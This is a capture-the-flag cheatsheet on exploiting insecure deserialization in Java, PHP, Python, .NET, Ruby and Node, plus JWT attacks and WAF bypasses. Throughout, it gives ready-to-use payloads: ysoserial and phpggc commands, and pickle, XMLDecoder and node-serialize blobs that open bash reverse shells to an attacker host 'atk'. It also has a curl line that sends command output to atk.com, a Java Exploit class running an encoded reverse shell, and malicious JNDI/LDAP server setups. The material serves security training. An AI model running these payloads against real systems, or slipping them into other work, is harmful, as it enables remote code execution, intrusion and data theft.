# Insecure Deserialization — Hard CTF Web Cheatsheet

> Turn `unserialize($user_input)` / `pickle.loads(...)` / `ObjectInputStream.readObject()` / `BinaryFormatter.Deserialize(...)` / `Marshal.load(...)` into **RCE**, file read, SSRF, or auth bypass.
> Easy CTF = pop a known gadget with **ysoserial** / **phpggc** / Python pickle. Hard CTF = no public gadget exists in the classpath → you build your own POP chain by reading source. Optimize for **identifying the format + the available gadget surface**.

---

## 0. The CTF mental model (read this first)

A deserialization challenge has 5 walls:

1. **Surface wall** — does user input reach a deserializer? (Cookie, hidden form, body, header, ViewState, base64 blob, binary upload.)
2. **Format wall** — *which* serializer? (Java native / PHP / Python pickle / .NET binary / Ruby Marshal / Node `node-serialize` / YAML / JSON-with-types / XML.) Magic-byte / structure-aware fingerprinting.
3. **Gadget wall** — what classes/objects exist in the runtime's classpath/loaded modules? Public ysoserial/phpggc gadgets often miss; you may need to build.
4. **Trigger wall** — what action causes deserialization? (Login load, session restore, cache fetch, queue handler, log replay.) Sometimes deserialization happens lazily — you must force it.
5. **Output wall** — is RCE the goal, or file-read / blind / time-based? Some POP chains are info-only; others are full shell.

Easy CTF = wall 4 obvious (`PHPSESSID` cookie) + wall 3 has a public gadget. Hard CTF = walls 2–4 stacked + a tiny classpath + a sandbox.

### Signals it's a deserialization challenge

- Cookies / hidden form fields / `Authorization` headers containing **base64 blobs** that don't look like JWT.
- Magic-byte prefixes in body / cookie: `aced` (Java), `O:N:` (PHP), `\x80\x04` (Python pickle), `H4sI` (gzip-of-anything — often a serialized blob), `rO0` (base64 of `aced`), `\x00\x01\x00\x00` (.NET BinaryFormatter).
- Stack traces mentioning `readObject`, `ObjectInputStream`, `unserialize`, `pickle.loads`, `BinaryFormatter`, `Marshal.load`, `yaml.load`, `node-serialize`.
- `Content-Type: application/x-java-serialized-object`.
- Errors mentioning gadget class names (`InvocationHandler`, `TemplatesImpl`, `Runtime`).
- ViewState (`__VIEWSTATE`) in ASP.NET pages.
- App accepts XML — XMLDecoder / SoapFormatter / XStream possible.
- Custom "session blob" / "save state" / "remember me" / "import config" features.

### Identification — quick probes

1. **Find the blob** — every cookie, hidden input, header, body field. Decode base64 / URL-decode.
2. **Look at first bytes** — see §1.4 magic-byte table.
3. **Tamper one byte** — does the app 500 with a specific deserializer's error class? That confirms the format.
4. **Re-serialize a benign object** of that class and resubmit — works? Format confirmed, parser is lenient.

---

## 1. Detection — universal probes

### 1.1 Magic-byte cheatsheet (by language)

| First bytes (hex)   | First bytes (b64)              | Format                                       |
|---------------------|--------------------------------|----------------------------------------------|
| `ac ed 00 05`       | `rO0AB`                        | Java `ObjectOutputStream` (`Serializable`)   |
| `4f 3a XX 3a "..."` | `Tzo...`                       | PHP `serialize()` — `O:N:"ClassName":...`    |
| `61 3a XX 3a {...}` | `YTo...`                       | PHP array `a:N:{...}`                        |
| `73 3a XX 3a "..."` | `czo...`                       | PHP string `s:N:"..."`                       |
| `80 03` or `80 04`  | `gAM`/`gAQ`                    | Python pickle (proto 3 / 4)                  |
| `80 05`             | `gAU`                          | Python pickle (proto 5, Python 3.8+)         |
| `28 64 70`          | `KGRw`                         | Python pickle (proto 0, text)                |
| `00 01 00 00 00 ff` | `AAEAAAD/`                     | .NET BinaryFormatter                          |
| `04 08`             | `BAg`                          | Ruby Marshal (`Marshal::MAJOR_VERSION=4`)    |
| `3a` (`:`) start    | `Og`                           | Ruby YAML (Psych)                            |
| `{...}` with `__class__`/`py/object` | `eyJfX2Ns...` | Python `jsonpickle`                          |
| `{"rce":"_$$ND_FUNC$$_..."}` | varies                | Node `node-serialize`                        |
| `H4sIA...`          | `H4sIAA`                       | gzip (often wraps a serialized blob)         |
| `<?xml ...<java`   | `PD94bWwg...`                  | Java `XMLDecoder` / `XStream`                |
| `<MsgPack>`         | binary header                  | MessagePack                                  |
| `BF 5...` or `cf 5...` | varies                      | CBOR                                          |

`base64 -d <blob> | xxd | head -3` → match magic.

### 1.2 Tampering oracle

Replace one byte with `00` or `FF`. The error class tells you the deserializer.

| Error fragment                                          | Language/Format             |
|---------------------------------------------------------|-----------------------------|
| `java.io.StreamCorruptedException`                      | Java native                 |
| `java.lang.ClassNotFoundException`                      | Java native (missing gadget)|
| `unserialize(): Error at offset N of M bytes`           | PHP                         |
| `_pickle.UnpicklingError`                               | Python pickle               |
| `pickle.UnpicklingError`                                | Python pickle               |
| `cPickle.UnpicklingError`                               | Python 2 pickle             |
| `System.Runtime.Serialization.SerializationException`   | .NET BinaryFormatter         |
| `Newtonsoft.Json.JsonSerializationException`            | JSON.NET                    |
| `JsonReaderException` + `$type`                         | JSON.NET TypeNameHandling   |
| `Marshal data too short`                                | Ruby Marshal                |
| `TypeError: not valid JSON`                             | Node JSON (irrelevant — not deserialization) |
| `node-serialize` in stack                               | node-serialize              |
| `org.yaml.snakeyaml.constructor.ConstructorException`  | Java SnakeYAML              |
| `yaml.constructor.ConstructorError`                     | Python PyYAML                |
| `InvalidClassException`                                 | Java native (different SUID) |

### 1.3 Confirm with a benign round-trip

Submit a serialized blob *you* generate of a trivial class (e.g. `java.util.HashMap`, PHP `stdClass`, Python `dict`). Should round-trip successfully → confirms server deserializes user input as that format.

### 1.4 Content-Type oracles

`Content-Type: application/x-java-serialized-object` is a giveaway. Same for `application/xml` + `<java>` element = XMLDecoder.

---

## 2. Server fingerprinting (which runtime)

If you don't know the language yet:

| Signal                                | Language          |
|---------------------------------------|-------------------|
| `Set-Cookie: PHPSESSID`               | PHP               |
| `Set-Cookie: JSESSIONID`              | Java              |
| `Set-Cookie: ASP.NET_SessionId`       | .NET              |
| `Set-Cookie: connect.sid`             | Node              |
| `Set-Cookie: _rails_session`          | Ruby              |
| `Set-Cookie: csrftoken`+`sessionid`   | Django/Python     |
| `X-Powered-By: PHP/8.x`               | PHP               |
| `X-Powered-By: Express`               | Node              |
| `X-Powered-By: ASP.NET`               | .NET              |
| `Server: Apache-Coyote`               | Java/Tomcat       |
| `Server: Microsoft-IIS`               | .NET              |
| `Set-Cookie: laravel_session`         | PHP/Laravel       |
| `__VIEWSTATE` hidden input            | ASP.NET WebForms  |

---

# PART A — JAVA

---

## 3. Java native serialization ⭐⭐⭐

Magic: `AC ED 00 05` (binary) / `rO0AB` (base64).

The classic. `ObjectInputStream.readObject()` calls `readObject()` on the deserialized class — any class with a vulnerable `readObject` / `finalize` / `equals` / `hashCode` becomes a gadget root.

### 3.1 ysoserial — the workhorse

```bash
java -jar ysoserial.jar CommonsCollections6 'curl atk.com/?$(id|base64 -w0)' > payload.bin
java -jar ysoserial.jar CommonsCollections5 'bash -c "bash -i >& /dev/tcp/atk/9999 0>&1"' > payload.bin
java -jar ysoserial.jar Spring1 'id' > payload.bin
java -jar ysoserial.jar URLDNS 'http://OOB.attacker.com' > payload.bin
```

Pipe → base64 → submit in cookie / body / file upload.

### 3.2 ysoserial gadget catalog (try in order)

| Gadget chain      | Needs in classpath                       | Behaviour                         |
|-------------------|------------------------------------------|-----------------------------------|
| `URLDNS`          | nothing! (JRE only)                       | DNS-only — DETECTION oracle       |
| `JRMPClient`      | nothing                                   | Connect-back to attacker RMI       |
| `CommonsCollections1-7` | commons-collections 3.x or 4.x      | RCE                                |
| `CommonsBeanutils1` | commons-beanutils                       | RCE                                |
| `Hibernate1/2`    | Hibernate 4-5                            | RCE                                |
| `Spring1/2`       | spring-core / spring-aop                 | RCE                                |
| `Groovy1`         | Groovy                                   | RCE                                |
| `Jdk7u21`         | JDK ≤7u21                                | RCE on old JREs                   |
| `Rome`            | rome-utils                                | RCE                                |
| `Click1`          | click                                    | RCE                                |
| `JBossInterceptors1` | JBoss                                  | RCE                                |
| `Wicket1`         | wicket                                   | RCE                                |
| `Vaadin1`         | Vaadin 7                                 | RCE                                |
| `MozillaRhino1/2` | Mozilla Rhino                            | RCE                                |
| `Myfaces1/2`      | MyFaces                                   | RCE                                |
| `BeanShell1`      | BeanShell                                 | RCE                                |
| `C3P0`            | c3p0 connection pool                     | RCE                                |
| `AspectJWeaver`   | AspectJ                                   | RCE                                |

**Strategy**: throw `URLDNS` first → confirms deserialization works + leaks classpath via timing. Then try gadgets in popularity order.

### 3.3 URLDNS — the detection oracle

```bash
java -jar ysoserial.jar URLDNS http://abc.atk.com > urldns.bin
base64 < urldns.bin
```

Submit. Watch Burp Collaborator / interactsh. If `abc.atk.com` is hit → deserialization confirmed + DNS egress available + JRE classpath sufficient.

### 3.4 JNDI injection (Log4Shell family) ⭐⭐⭐

When the gadget reaches `Naming.lookup()` / `Context.lookup()` / `LDAPContext` / `JNDI`, you can point it at attacker-controlled LDAP/RMI:

```
ldap://atk.com/Exploit
rmi://atk.com/Exploit
ldaps://atk.com/Exploit
```

Run **JNDI-Exploit-Kit** / **marshalsec ldap server**:

```bash
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://atk.com:8888/#Exploit"
# host Exploit.class at http://atk.com:8888/Exploit.class
```

`Exploit.class`:

```java
public class Exploit {
    static { Runtime.getRuntime().exec("bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdGsvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}"); }
}
```

### 3.5 Format variants

- **Plain bytes** (most common) — `AC ED 00 05`.
- **Base64-encoded** — when traveling over text channels (cookies, JSON).
- **Gzipped** — `H4sIA...` first; un-gzip to find `rO0AB`.
- **Inside a JSON field** — `{"data":"rO0AB..."}` — extract, decode, re-encode after tamper.
- **Inside a multipart upload** — `Content-Type: application/x-java-serialized-object`.

### 3.6 Java serialization filter (JEP 290) bypass

Modern JREs ship `ObjectInputFilter`. Bypass routes:

- Find a gadget whose root class IS allowlisted but whose internals reach disallowed.
- Use **`UnicastRef` / RMI** instead of full readObject chain.
- Find an app-installed deserialization endpoint without the filter.
- Use `Externalizable` chain when filter blocks `Serializable`-style.

### 3.7 Spring `RemoteInvocation` / Actuator chain

Spring Actuator's `/actuator/env`, `/heapdump`, `/jolokia/exec` exposes class instantiation — chained with Java-serialization-disabled apps for parallel RCE path.

---

## 4. Java XMLDecoder ⭐⭐⭐

Magic: starts with `<?xml ...><java`. Universal RCE.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<java version="1.7.0_80" class="java.beans.XMLDecoder">
  <object class="java.lang.ProcessBuilder">
    <array class="java.lang.String" length="3">
      <void index="0"><string>bash</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>bash -i >&amp; /dev/tcp/atk/9999 0>&amp;1</string></void>
    </array>
    <void method="start"/>
  </object>
</java>
```

No gadget needed — it's literally a class-instantiation DSL.

XMLDecoder reaches a CTF endpoint via:
- Direct user-uploaded `.xml`.
- Spring legacy MVC accepting `Content-Type: text/xml`.
- WebLogic / WebSphere legacy.
- Hibernate config import.

---

## 5. Java SnakeYAML ⭐⭐

Magic: starts with YAML (text). Vulnerable when `yaml.load()` (not `safe_load`) on user YAML.

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://atk.com:8000/"]
  ]]
]
```

Host `atk.com:8000` with a fake JAR containing `META-INF/services/javax.script.ScriptEngineFactory` → triggers static block in your class → RCE.

Tool: **marshalsec** — `marshalsec.SnakeYAML "http://atk.com:8000/#Exploit"`.

---

## 6. Jackson polymorphic deserialization ⭐⭐

When `ObjectMapper.enableDefaultTyping()` is set and JSON contains `@type`:

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://atk.com/Exploit","autoCommit":true}
```

→ JNDI lookup → RCE (Log4Shell-style). Tons of gadgets — see **CVE-2017-7525** lineage.

Variants depending on Jackson version:

```json
{"@type":"org.springframework.aop.config.MethodLocatingFactoryBean", ...}
{"@type":"org.apache.tomcat.dbcp.dbcp2.BasicDataSource", "driverClassLoader":..., ...}
{"@type":"com.mchange.v2.c3p0.JndiRefForwardingDataSource", ...}
```

ysoserial-style payloads for Jackson live in the **JNDI** family.

---

## 7. XStream ⭐⭐

XML-based Java serializer. Vulnerable when `XStream.fromXML(userXml)` without allowlist.

```xml
<map>
  <entry>
    <jdk.nashorn.internal.objects.NativeString>
      <flags>0</flags>
      <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data">
        <dataHandler>
          <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource">
            <is class="javax.crypto.CipherInputStream">
              ...
            </is>
          </dataSource>
        </dataHandler>
      </value>
    </jdk.nashorn.internal.objects.NativeString>
  </entry>
</map>
```

(Full XStream RCE payloads in marshalsec / ysoserial; XStream-specific.)

---

# PART B — PHP

---

## 8. PHP `unserialize()` ⭐⭐⭐

Magic: `O:N:"ClassName":` (object), `a:N:` (array), `s:N:` (string).

`unserialize($userInput)` calls magic methods on the resulting object: `__wakeup`, `__destruct`, `__toString`, `__call`, `__get`, `__set`. Any class with a dangerous magic method becomes a gadget root.

### 8.1 PHP serialize format primer

```
NULL                  → N;
true/false            → b:1; / b:0;
integer 42            → i:42;
double 3.14           → d:3.14;
string "abc"          → s:3:"abc";
array [1,2,3]         → a:3:{i:0;i:1;i:1;i:2;i:2;i:3;}
object SomeCls{x=1}   → O:7:"SomeCls":1:{s:1:"x";i:1;}
```

Editable as a text format.

### 8.2 Magic methods that fire

| Method            | Trigger                                                          |
|-------------------|------------------------------------------------------------------|
| `__wakeup()`      | Called immediately after unserialize. **First firing point.**    |
| `__destruct()`    | When object goes out of scope (end of script). **Reliable.**     |
| `__toString()`    | When object cast to string (echo, concat, `(string)`).           |
| `__call(n,a)`     | Calling undefined method.                                          |
| `__get/__set`     | Accessing undefined property.                                     |
| `__invoke()`      | Calling object as a function.                                     |
| `__unserialize()`| PHP 7.4+ — replaces `__wakeup` if defined.                         |

### 8.3 phpggc — the workhorse

```bash
phpggc Laravel/RCE9 system 'id'                       # outputs serialized payload
phpggc Symfony/RCE4 system 'id'
phpggc Drupal7/FW1 system 'id'
phpggc WordPress/RCE1 system 'id'
phpggc CodeIgniter4/RCE1 system 'id'
phpggc Wallabag/RCE1 system 'id'
phpggc Magento/SQLI1 'id'
phpggc Magento/RCE1 system 'id'
phpggc Yii/RCE2 system 'id'
phpggc Slim/RCE1 system 'id'
phpggc TYPO3/RCE1 system 'id'

# Generic SPL/Phar
phpggc Monolog/RCE1 system 'id'                       # works in many apps that import Monolog
phpggc Doctrine/FW1 system 'id'
phpggc Guzzle/FW1 system 'id'
phpggc Guzzle/RCE1 system 'id'                        # newer Guzzle versions

# Output formats
phpggc -p phar Monolog/RCE1 system 'id' > exploit.phar
phpggc -b Monolog/RCE1 system 'id'                    # base64
phpggc -u Monolog/RCE1 system 'id'                    # URL-encoded
phpggc -j Monolog/RCE1 system 'id'                    # JSON-encoded
```

### 8.4 phar:// — deserialization without unserialize() call ⭐⭐⭐

`.phar` files contain a serialized metadata section. *Any* PHP file function that touches a `phar://` path triggers deserialization:

```php
file_exists('phar://x.phar')
file_get_contents('phar://x.phar/y')
fopen('phar://x.phar')
is_file('phar://x.phar')
filesize('phar://x.phar')
hash_file('md5','phar://x.phar')
```

Even `imagecreatefromjpeg('phar://x.phar')` triggers it.

**Workflow:**

1. Generate phar with embedded gadget metadata:

```bash
phpggc -p phar Monolog/RCE1 system 'id' > exploit.phar
```

2. Upload as `image.jpg` (phar tolerates any extension; you can prepend GIF magic).

3. Trigger via any file function that takes user-controlled path.

PHP 8 disables phar:// wrapper by default unless `phar.readonly=0` — but many CTF/apps re-enable.

### 8.5 Polyglot phar + image

```bash
phpggc -p phar -pj cat.jpg Monolog/RCE1 system 'id' > shell.phar
```

The phar starts with JPG magic bytes — passes image upload filter, runs as phar when triggered.

### 8.6 Manual POP chain construction (when no public gadget)

1. Read source → find all classes with magic methods.
2. Look at `__destruct` / `__wakeup` — what do they call?
3. Chain: class A's `__destruct` calls something with controllable property → that goes to class B's `__toString` → ... → ends at `system($x)`.

Typical end-gadgets:
- `call_user_func($f, $a)`
- `eval($code)`
- `system($cmd)`
- `include($path)` → LFI → RCE via log poisoning

### 8.7 Property private/protected name encoding

```
public $x          → s:1:"x";
protected $y       → s:4:"\0*\0y";        (null + * + null + name)
private MyClass $z → s:8:"\0MyClass\0z";  (null + class + null + name)
```

Critical when manually building payloads.

### 8.8 PHP 7.4 `__unserialize` / __wakeup change

If `__unserialize(array $data)` is defined, it's used instead of `__wakeup` + property assignment. Some chains break here.

### 8.9 Length-mismatch trick (PHP <7.1)

`O:7:"FooBar":1:{...}` with wrong class name length (e.g. `O:8:"FooBar":...`) — older PHP silently extended the read. Modern: errors. Old CTF: still useful.

---

# PART C — PYTHON

---

## 9. Python pickle ⭐⭐⭐

Magic: `\x80\x03` (proto 3), `\x80\x04` (proto 4), `\x80\x05` (proto 5).

`pickle.loads(userInput)` is **never safe**. Pickle's opcodes include `REDUCE` which calls any callable with any args. RCE in one payload.

### 9.1 Universal RCE pickle

```python
import pickle, os, base64
class P:
    def __reduce__(self):
        return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(P())).decode())
```

Output a base64 blob → submit anywhere pickle.loads happens.

### 9.2 Reverse shell

```python
import pickle, os, base64
class P:
    def __reduce__(self):
        return (os.system, ('bash -c "bash -i >& /dev/tcp/atk/9999 0>&1"',))
print(base64.b64encode(pickle.dumps(P())).decode())
```

### 9.3 RCE via `subprocess`

```python
import pickle, subprocess, base64
class P:
    def __reduce__(self):
        return (subprocess.check_output, (['id'],))
```

### 9.4 RCE via `exec`

```python
import pickle, base64
class P:
    def __reduce__(self):
        return (exec, ("import os; os.system('id')",))
```

### 9.5 Read file (no exec available)

```python
class P:
    def __reduce__(self):
        return (open, ('/etc/passwd',))
```

Returns a file object — server typically iterates → returns content.

### 9.6 Pickle without `__reduce__` (raw opcodes)

When you can't run Python locally, hand-craft:

```
c__builtin__\nsystem\n(S'id'\ntR.
```

Or in proto 0:

```
cposix\nsystem\n(S'id'\ntR.
```

Useful for hand-injecting into JSON / cookies.

### 9.7 Pickle file-read with output

```python
class P:
    def __reduce__(self):
        return (eval, ("__import__('os').popen('id').read()",))
```

### 9.8 Common Python pickle sources in apps

- Flask/Django **session cookies** when using `pickle` serializer (default in some setups).
- Celery message bodies.
- Redis `pickle.loads` of values.
- Custom RPC.
- ML model loading (`torch.load`, `joblib.load`, `tf.keras.models.load_model`) — they all use pickle.
- Django's `SECRET_KEY`-signed pickle (the signing requires the key; leak via XXE / SSRF).

### 9.9 Detecting which protocol

Test bytes `80 03` / `80 04` / `80 05` until one round-trips. Or read source.

---

## 10. Python PyYAML ⭐⭐

`yaml.load(userYaml)` (NOT `safe_load`) → RCE.

```yaml
!!python/object/apply:os.system ["id"]
!!python/object/apply:subprocess.check_output [["id"]]
!!python/object/apply:eval ["__import__('os').system('id')"]
!!python/object/apply:os.popen ["id"]
!!python/object/new:os.system ["id"]
```

Modern PyYAML defaults safe_load (since 5.1) — but legacy code + `Loader=Loader` argument still vulnerable.

### 10.1 Bypassing `FullLoader` (CVE-2020-1747)

```yaml
!!python/object/new:yaml.MappingNode
  listitems: !!str
  state:
    tag: !!str dummy
    value: !!str dummy
    extender: !!python/name:exec
    extender_args: ['__import__("os").system("id")']
```

(Specific CVE-2020-1747 chain.)

### 10.2 Bypassing custom-class loaders

`yaml.load(input, Loader=CustomLoader)` — if `CustomLoader` whitelists certain types but not `subprocess`, exploit those.

---

## 11. Python jsonpickle ⭐

```json
{"py/object": "os.system", "py/newargs": ["id"]}
```

Or:

```json
{"py/reduce": [{"py/type": "os.system"}, {"py/tuple": ["id"]}]}
```

---

## 12. Python marshal / shelve / dill

- `marshal.loads()` — only Python objects of basic types; RCE via code-object trick (`types.CodeType`).
- `shelve` — uses pickle internally → same RCE.
- `dill` — extended pickle → same.

---

# PART D — .NET

---

## 13. .NET BinaryFormatter ⭐⭐⭐

Magic: `00 01 00 00 00 FF FF FF FF`.

`BinaryFormatter.Deserialize(stream)` → RCE via **ysoserial.net**.

```bash
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "calc"
ysoserial.exe -g TextFormattingRunProperties -f Json.Net -o base64 -c "powershell -enc <b64>"
ysoserial.exe -g WindowsIdentity -f Json.Net -o base64 -c "id"
```

### 13.1 ysoserial.net gadgets

| Gadget                          | Format(s)                         | Use                              |
|---------------------------------|-----------------------------------|----------------------------------|
| `TypeConfuseDelegate`           | BinaryFormatter, NetDataContractSerializer | Universal                |
| `TextFormattingRunProperties`   | Json.Net (TypeNameHandling)       | Most reliable Json.Net           |
| `ObjectDataProvider`            | XML Soap, Json.Net                | Universal XML                    |
| `PSObject`                      | Multiple                          | PowerShell                       |
| `WindowsIdentity`               | Json.Net                          | Specific                         |
| `WindowsClaimsIdentity`         | Json.Net                          | Specific                         |
| `SessionSecurityToken`          | Json.Net                          | ASP.NET                          |
| `ToolboxItemContainer`          | BinaryFormatter                   | Universal                        |
| `RolePrincipal`                 | Json.Net                          | ASP.NET                          |

### 13.2 Formats supported

- BinaryFormatter
- LosFormatter (ViewState!)
- NetDataContractSerializer
- SoapFormatter
- Json.Net (TypeNameHandling enabled)
- XmlSerializer (with `XmlElement` indirection — gadget needed)
- DataContractSerializer (less commonly exploitable)

### 13.3 .NET ViewState RCE ⭐⭐⭐

`__VIEWSTATE` is a base64 LosFormatter blob. If MAC key is known / disabled, full RCE.

```bash
# Need ASP.NET machine key — leak via XXE / LFI / config disclosure
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  --validationkey="<hex>" \
  --validationalg="<alg>" \
  --decryptionkey="<hex>" \
  --decryptionalg="<alg>" \
  -c "id"
```

When MAC disabled (`enableViewStateMac=false`): just sign the gadget with empty key. Many legacy apps.

ViewState chains are the #1 .NET CTF win.

### 13.4 Json.Net TypeNameHandling

```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
  "MethodName": "Start",
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
    "StartInfo": {
      "FileName": "cmd",
      "Arguments": "/c id"
    }
  }
}
```

Triggers when `TypeNameHandling.Auto` or `All` is set.

### 13.5 SoapFormatter (SOAP)

```xml
<SOAP-ENV:Envelope ...>
  <SOAP-ENV:Body>
    <a1:ObjectDataProvider id="ref-1" xmlns:a1="...">
      ...
    </a1:ObjectDataProvider>
  </SOAP-ENV:Body>
</SOAP-ENV:Envelope>
```

ysoserial.net generates these — `--format Soap`.

### 13.6 XAML loader

`XamlReader.Load(userXaml)`:

```xml
<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
                    xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
                    xmlns:System="clr-namespace:System;assembly=mscorlib"
                    xmlns:Diag="clr-namespace:System.Diagnostics;assembly=system">
  <ObjectDataProvider x:Key="LaunchCalc"
                      ObjectType="{x:Type Diag:Process}"
                      MethodName="Start">
    <ObjectDataProvider.MethodParameters>
      <System:String>cmd</System:String>
      <System:String>/c id</System:String>
    </ObjectDataProvider.MethodParameters>
  </ObjectDataProvider>
</ResourceDictionary>
```

---

# PART E — RUBY

---

## 14. Ruby Marshal ⭐⭐

`Marshal.load(userInput)` → RCE if a gadget chain exists. Ruby gadgets typically chain `_load` / `marshal_load` magic methods.

### 14.1 Universal Ruby gadget

```ruby
require 'gem/dependency'   # or similar
# Or use known chains from "ruby deserialization" research
```

### 14.2 Erb / YAML

Ruby YAML (Psych) supports `!ruby/object`:

```yaml
--- !ruby/object:Gem::Installer
  i: x
--- !ruby/object:Gem::SpecFetcher
  i: y
--- !ruby/object:Gem::Requirement
  requirements:
    !ruby/object:Gem::Package::TarReader
      io: &1 !ruby/object:Net::BufferedIO
        io: &1 !ruby/object:Gem::Package::TarReader::Entry
          read: 0
          header: "abc"
        debug_output: &1 !ruby/object:Net::WriteAdapter
          socket: &1 !ruby/object:Gem::RequestSet
            sets: !ruby/object:Net::WriteAdapter
              socket: !ruby/module 'Kernel'
              method_id: :system
            git_set: id
          method_id: :resolve
```

(Universal Rails / Ruby YAML.load → system('id'); paste from PayloadsAllTheThings.)

### 14.3 Rails 4-7 cookie sessions

Rails session cookies use Marshal or JSON serialization, signed with `secret_key_base`. If the key leaks → forge cookie → arbitrary deserialization → RCE.

Tools: **rails-cookie-decoder**, **secret_key_finder**.

### 14.4 Oj (fast Ruby JSON)

`Oj.load(input)` and `Oj.object_load(input)` support `^o` (object) and `^c` (class) — RCE.

```json
{"^o":"Gem::Installer","i":1}
```

---

# PART F — NODE.JS

---

## 15. node-serialize ⭐⭐

The classic Node RCE library. `serialize.unserialize(userInput)` → RCE.

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id', function(err,stdout,stderr){console.log(stdout)});}()"}
```

The `_$$ND_FUNC$$_` prefix triggers `eval`. Self-invoking IIFE = immediate execution.

### 15.1 Reverse shell

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('bash -c \"bash -i >& /dev/tcp/atk/9999 0>&1\"', function(err,stdout,stderr){})}()"}
```

### 15.2 serialize-javascript

Similar interface, also vulnerable when used with `{ isJSON: false }` or older versions.

### 15.3 funcster

Old library, similar idea — RCE via crafted JSON.

### 15.4 vm.runInNewContext (not deserialization, but adjacent)

```javascript
vm.runInNewContext('this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id")', {})
```

When app evals user JSON content as VM script.

---

# PART G — Cross-cutting

---

## 16. JWT — adjacent but worth knowing

JWT isn't deserialization per se but lives in the same "trust-the-blob" space.

### 16.1 alg=none

```
header.payload.
```

Header: `{"alg":"none","typ":"JWT"}`. No signature segment. Some verifiers accept.

### 16.2 alg=HS256 with public key as secret (RS256→HS256 confusion)

If app has RSA public key, attacker signs with HS256 using the public key as the HMAC secret. Verifier loads the public key thinking RS256 verify; if downgraded to HS256, the same key is used as HMAC secret → passes.

### 16.3 kid / x5u / jku injection

`kid` field references key by ID. Inject SQLi (`kid=../../dev/null`), path traversal (read file → use as HMAC secret), or URL (host attacker JWK).

### 16.4 Tools

- **jwt_tool**, **jwt-cracker**, **jwt-key-confusion**.
- **PortSwigger JWT Editor** Burp extension.

---

## 17. Cross-language oracle for blind deserialization

When you have no output and no obvious classpath:

1. **DNS oracle** via gadget (URLDNS for Java, `socket.gethostbyname` for Python, `gethostbyname` for PHP `Monolog/InteractsWith*`).
2. **Time oracle** — sleep gadget.
3. **HTTP oracle** — fetch attacker URL.
4. **File-write oracle** — create file, then check via separate endpoint.

---

## 18. WAF / filter bypass

### 18.1 Java

- Gzip the payload — `Content-Encoding: gzip`.
- Wrap in JSON / XML — `{"data":"<b64 of rO0AB...>"}`.
- Split into multiple base64 fragments via custom header / cookie.
- Use less-common gadgets — `Click1`, `Wicket1`, `Vaadin1` — many WAFs only flag `CommonsCollections`.

### 18.2 PHP

- Base64 the serialized payload — many filters only flag raw `O:` literal.
- URL-encode each character.
- Wrap in phar (filters often miss phar://).
- Polyglot phar+image to defeat magic-byte check.
- Newline in property name: `s:5:"x\nx"` — some filters split on `\n`.

### 18.3 Python pickle

- Base64-encode + gzip.
- Use proto 0 (text) when filter blocks proto 3+.
- Use lesser-known callables — `posix.system` instead of `os.system`.

### 18.4 .NET

- Use Json.Net format if BinaryFormatter blocked.
- Sign ViewState with leaked machine key.
- Use SoapFormatter when JSON blocked.

---

## 19. Recent hard-CTF deserialization archetypes (2023–2026)

1. **Java URLDNS** detection on a session blob → confirms deserialization + JNDI egress works → JNDI-Exploit-Kit → RCE.
2. **Spring Boot Actuator `/heapdump` + ysoserial RemoteCodebase chain** — leaked classpath via heapdump → custom gadget.
3. **Apache Commons Text 1.10 (CVE-2022-42889) "Text4Shell"** — `${script:javascript:...}` in lookup → RCE.
4. **Java SnakeYAML through Spring Boot's `application.yml` import** feature.
5. **Jackson `@type` JdbcRowSetImpl JNDI** when Default Typing enabled.
6. **XMLDecoder via WebLogic legacy endpoint** — direct XML upload.
7. **PHP Monolog/RCE1 via phar://** triggered by `file_exists` on user-controlled upload path.
8. **PHP Polyglot phar+JPG** uploaded as profile picture, triggered by `getimagesize` server-side.
9. **PHP Laravel `XSRF-TOKEN` cookie** (encrypted serialized) — when key leaked via Debug page, forge → RCE.
10. **PHP custom POP chain** built from app source — chain `__destruct` → `call_user_func` → `system`.
11. **Python pickle in Flask session** when `flask.session_interface = pickle`-backed.
12. **Python pickle in Celery task** body when broker is reachable (Redis/Rabbit).
13. **PyYAML.load via "import config"** feature — full RCE.
14. **Django pickle session** when `SESSION_SERIALIZER` set to pickle (deprecated).
15. **PyTorch `torch.load` model upload** — pickle inside .pt file.
16. **.NET ViewState RCE** with leaked `<machineKey>` from web.config disclosure.
17. **.NET Json.Net `TextFormattingRunProperties`** via API endpoint with TypeNameHandling.
18. **.NET XAML loader** via uploaded `.xaml` config.
19. **Ruby YAML.load in Rails Active Job** queue.
20. **Ruby `Marshal.load` of cookie** when `secret_key_base` leaked.
21. **Node `node-serialize` in old SaaS** still found in CTF imports.
22. **Java JNDI via `log4j` v2.x** (Log4Shell) — JNDI string in user-controlled input logged → RCE.
23. **Spring4Shell** (CVE-2022-22965) — class property mass-assignment → modify tomcat access log path → drop webshell.
24. **Java ObjectInputStream filter bypass** via novel gadget chain not in ysoserial.
25. **Polyglot serialization** — same blob is valid Java + valid YAML + valid pickle (rare but seen in CTF gimmicks).

---

## 20. Tools

| Tool                  | Use                                                              |
|-----------------------|------------------------------------------------------------------|
| **ysoserial**         | Java deserialization gadget generator.                           |
| **ysoserial.net**     | .NET equivalent (BinaryFormatter, Json.Net, etc.).               |
| **phpggc**            | PHP gadget generator.                                            |
